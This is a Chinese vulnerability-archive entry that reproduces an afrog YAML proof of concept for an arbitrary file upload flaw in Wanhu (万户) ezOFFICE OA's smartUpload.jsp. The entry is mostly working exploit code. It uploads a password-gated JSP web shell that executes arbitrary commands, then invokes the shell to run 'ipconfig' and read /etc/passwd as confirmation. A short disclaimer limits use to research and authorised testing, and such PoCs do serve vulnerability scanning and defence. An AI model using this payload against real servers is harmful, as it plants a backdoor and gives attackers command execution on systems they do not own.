---
title: 'wanhu-oa-smartupload-upload-file: 万户OA smartUpload.jsp 任意文件上传漏洞(需自行上传验证)'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-smartupload-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/2fgbBXNKXCUfCSNzFIFfu-vvx3RiV3zx4CmWWvmeauWVAcrxDaST1dGbUQPQ92HdWMLcV-mKPz8LjsE3v8-Gd5Qwz60dRuyAMxrM7gExMg7VJiAlanpJSPVhzG8g5v-uvxtl0n7UlThXEITvzxsRqNJfQgSQ8g
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-smartUpload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1276891.html
- https://www.ddpoc.com/DVB-2024-6862.html
- https://qkl.seebug.org/vuldb/ssvid-89504
- http://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2014-067391
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# wanhu-oa-smartupload-upload-file: 万户OA smartUpload.jsp 任意文件上传漏洞(需自行上传验证)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2fgbBXNKXCUfCSNzFIFfu-vvx3RiV3zx4CmWWvmeauWVAcrxDaST1dGbUQPQ92HdWMLcV-mKPz8LjsE3v8-Gd5Qwz60dRuyAMxrM7gExMg7VJiAlanpJSPVhzG8g5v-uvxtl0n7UlThXEITvzxsRqNJfQgSQ8g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA smartUpload.jsp文件存在文件上传接口，且没有对文件类型进行过滤,导致任意文件上传漏洞app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-smartupload-upload-file

info:
  name: 万户OA smartUpload.jsp 任意文件上传漏洞(需自行上传验证)
  author: zan8in
  severity: critical
  verified: true
  description: |
    万户OA smartUpload.jsp文件存在文件上传接口，且没有对文件类型进行过滤,导致任意文件上传漏洞
    app="万户网络-ezOFFICE"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20smartUpload.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /defaultroot/extension/smartUpload.jsp?path=information&mode=add&fileName=infoPicName&saveName=infoPicSaveName&tableName=infoPicTable&fileMaxSize=0&fileMaxNum=0&fileType=gif,jpg,bmp,jsp,png&fileMinWidth=0&fileMinHeight=0&fileMaxWidth=0&fileMaxHeight=0
      headers:
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "\
            ------WebKitFormBoundary{{rboundary}}\r\n\
            Content-Disposition: form-data; name=\"photo\"; filename=\"shell.jsp\"\r\n\
            Content-Type: application/octet-stream\r\n\
            \r\n\
            <% if(\"023\".equals(request.getParameter(\"pwd\"))){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter(\"i\")).getInputStream(); int a = -1; byte[] b = new byte[2048]; out.print(\"<pre>\"); while((a=in.read(b))!=-1){ out.println(new String(b)); } out.print(\"</pre>\"); } %>\r\n\
            ------WebKitFormBoundary{{rboundary}}\r\n\
            Content-Disposition: form-data; name=\"continueUpload\"\r\n\
            \r\n\
            1\r\n\
            ------WebKitFormBoundary{{rboundary}}\r\n\
            Content-Disposition: form-data; name=\"submit\"\r\n\
            \r\n\
            上传继续\r\n\
            ------WebKitFormBoundary{{rboundary}}--\r\n\
          "
    expression: response.status == 200 && response.body.bcontains(b'infoPicSaveName.value+=";"+"')
    output:
      search: '".*infoPicSaveName\\.value\\+=\";\"\\+\"(?P<path>.+?)\\.jsp\".*".bsubmatch(response.body)'
      path: search["path"]
    stop_if_mismatch: true
  r1:
    request:
      method: GET
      path: /defaultroot/upload/information/{{path}}.jsp?pwd=023&i=ipconfig
    expression: response.status == 200 && response.body.bcontains(b'IP Address') && response.body.bcontains(b'Subnet Mask') && response.body.bcontains(b'Default Gateway') && response.body.bcontains(b'Ethernet adapter') && response.body.bcontains(b'Windows IP Configuration')
    stop_if_match: true
  r2:
    request:
      method: GET
      path: /defaultroot/upload/information/{{path}}.jsp?pwd=023&i=cat+/etc/passwd
    expression: response.status == 200  && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: (r0() && r1()) || (r0() && r2())
```

独立文件：[`pocs/2025/2025_wanhu-oa-smartupload-upload-file-万户oa-smartupload-jsp-任意文件上传漏洞-需自行上传验证.yaml`](../../pocs/2025/2025_wanhu-oa-smartupload-upload-file-万户oa-smartupload-jsp-任意文件上传漏洞-需自行上传验证.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-smartupload-upload-file.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-smartUpload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1276891.html
- https://www.ddpoc.com/DVB-2024-6862.html
- https://qkl.seebug.org/vuldb/ssvid-89504
- http://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2014-067391
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
